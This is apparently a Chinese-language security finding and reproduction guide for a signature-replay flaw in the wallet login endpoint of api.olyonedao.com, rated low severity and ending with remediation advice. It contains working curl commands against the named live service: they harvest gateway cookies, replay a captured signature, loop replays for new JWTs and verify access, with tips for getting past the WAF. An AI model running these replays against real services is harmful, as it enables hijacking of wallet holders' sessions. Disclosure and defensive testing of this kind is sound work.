# api.olyonedao.com POST /api/user/sign —— 钱包签名登录无 nonce / 无时间窗，历史签名永久重放换 JWT

## 0. 结论

`POST /api/user/sign` 的校验只有一步：`ecrecover(message, signature) == address`。

- **不校验 message 内 `Timestamp:` 的新鲜度**：16 小时前（甚至更久之前）的 message 照样通过。
- **不消费签名**：没有 nonce、没有一次性记录，同一 (message, signature) 可以无限次提交。
- 每次提交都返回 `code=0` 和一枚**全新的 JWT**。
- 返回的 `data.expire` 是「message 内 Timestamp + 固定时长」算出来的，与服务器当前时间无关，
  因此本次实测返回的 expire（2026-11-11 04:39:48）在实测时刻（16:39 UTC）**早已过期，token 却仍可正常鉴权**。

危害面：签名泄漏（前端日志 / 代理日志 / 浏览器扩展 / 钓鱼页签 / 客服截图）即等于该钱包地址的
**永久登录凭据**，且目标侧没有过期机制、也没有让旧签名失效的手段。

限定：签名与地址绑定 —— 改 `address` 而签名不变会 `Signature verification failed`，
所以这是「同一地址的会话恢复/永久重放」，**不是**任意账户接管，也不能横向切到他人身份 → 定级 low。

## 1. 前置条件

1. 目标可达：`https://api.olyonedao.com`
2. 一份历史登录凭据三元组 `(address, message, signature)`：
   ```
   Welcome to OLY ONE!\n\nSign this message to verify your wallet ownership.\n\nTimestamp:1794328742780
   ```
   （message 由前端拼装，`Timestamp` 为毫秒；只要签过一份就永久有效。）
3. 每个请求必须带：
   ```
   Origin: https://app.olyonedao.com
   Content-Type: application/json
   ```
4. **前置网关 cookie**：目标前面挂着 Cloudflare + 自研 WAF，需要 `acw_tc` / `cdn_sec_tc`。
   最省事的拿法 = 先裸发一次 `POST /api/user/sign`（body 随便/错误的也行），从 `Set-Cookie` 取。
   不带这两个 cookie 时网关会把请求伪造成业务 `401`，很容易被误判成「未授权，漏洞不成立」。
5. 本机有 HTTP 代理时 curl 必须加 `--noproxy '*'`，否则拿到代理页造成假阴性。

## 2. 复现步骤

### 2.1 取网关 cookie（可跳过，若已有）

```bash
curl -sS --noproxy '*' -i -X POST 'https://api.olyonedao.com/api/user/sign' \
  -H 'Origin: https://app.olyonedao.com' \
  -H 'Content-Type: application/json' \
  -d '{}' | grep -i '^set-cookie'
# 记下 acw_tc=...; cdn_sec_tc=...
```

### 2.2 重放历史签名（核心一步）

```bash
curl -sS --noproxy '*' -X POST 'https://api.olyonedao.com/api/user/sign' \
  -H 'Origin: https://app.olyonedao.com' \
  -H 'Content-Type: application/json' \
  -H 'Cookie: acw_tc=<ACW_TC>; cdn_sec_tc=<CDN_SEC_TC>' \
  -d '{
    "address": "0x<ADDRESS_A>",
    "signature": "0x<REDACTED_SIG>",
    "message": "Welcome to OLY ONE!\n\nSign this message to verify your wallet ownership.\n\nTimestamp:1794328742780"
  }'
```

期望返回：

```json
HTTP/1.1 200
{"code":"0","data":{"expire":"2026-11-11 04:39:48","token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."},"msg":"success"}
```

注意 `expire` 已经过去（实测时间 16:39 UTC），服务器仍签发并接受。

### 2.3 证明签名不被消费

把 2.2 的 body **一字不改**再发 3–5 次（间隔 >5s）：

```bash
for i in 1 2 3 4 5; do
  curl -sS --noproxy '*' -X POST 'https://api.olyonedao.com/api/user/sign' \
    -H 'Origin: https://app.olyonedao.com' \
    -H 'Content-Type: application/json' \
    -H 'Cookie: acw_tc=<ACW_TC>; cdn_sec_tc=<CDN_SEC_TC>' \
    --data-binary @sign_body.json | tee -a replay.log
  echo; sleep 6
done
grep -o '"token":"[^"]*"' replay.log | sort -u | wc -l
```

期望：5 次全部 `code=0`，且 `sort -u | wc -l` = 5（**每次都是新 token**）。
若第二次开始报 nonce used / expired，则防重放成立，本条不适用。

### 2.4 证明换来的 JWT 真能过鉴权

```bash
TOKEN='<2.2 或 2.3 返回的 token>'
curl -sS --noproxy '*' 'https://api.olyonedao.com/api/user/data/state' \
  -H "Authorization: $TOKEN" \
  -H 'Origin: https://app.olyonedao.com'
```

期望：

```json
HTTP/1.1 200
{"code":"0","data":{"isIndependent":"0"},"msg":"success"}
```

### 2.5 对照：危害边界（签名与地址绑定）

只把 `address` 换成另一个地址 `0x<ADDRESS_B>`、signature 与 message 不变：

```json
HTTP 200
{"code":"-1","data":null,"msg":"Signature verification failed"}
```

⇒ 重放只能恢复签名者自己的身份，不能切号。这是把它定为 low 而不是 high 的依据。

## 3. 判据汇总

| 观察 | 判定 |
|---|---|
| 旧 Timestamp（落后数小时/数天）仍 `code=0` | 无时间窗校验 |
| 同一 body 连发 N 次，得到 N 个不同 token，全 `code=0` | 签名不消费、无 nonce |
| 返回的 `expire` 按 message 内 Timestamp 推算（可能是过去时间） | 服务端没取当前时间做校验 |
| 新 token 调 `/api/user/data/state` → 200 且数据正确 | 重放具备真实登录效果 |
| 改 address 后 `Signature verification failed` | 签名绑定地址，影响限于单一钱包 |

## 4. 常见失败与误判

| 现象 | 原因 |
|---|---|
| 返回业务 `401 Unauthorized` | 没带网关 `acw_tc`/`cdn_sec_tc`，被前置 WAF 伪造成 401（**不是**漏洞不存在） |
| 403 / Cloudflare 挑战页 | 漏 `Origin`，或出口 IP 被墙 |
| 拿到代理页 / TLS reset | 走了本机代理，加 `--noproxy '*'` |
| `Signature verification failed` | message 被改过（前端原文一个字都不能动，含两处空行与 `\n`）、地址与签名不配对 |
| 第一次成功、第二次报 nonce/过期 | 该站点其实是「只对首次消费」的实现，按阴性处理 |
| token 拿到但 `/api/user/data/state` 401 | token 复制时带上了引号/截断；或 `Authorization` 头少了 `Bearer ` 前缀（本接口实测直接放裸 token 也通过，两个都试） |

## 5. 修复建议（给防守方）

- 服务端下发一次性 `nonce`，登录成功后立即消费（Redis `SETNX` + TTL），并把它写进 message。
- 校验 message 内时间戳与服务器时间差（建议 ≤5 分钟），过期即拒。
- 在 message 中加入 `domain`（绑定 app.olyonedao.com）与用途字段，避免跨端复用。
- JWT `exp` 以服务器当前时间为基准，不要从客户端提供的 Timestamp 推导。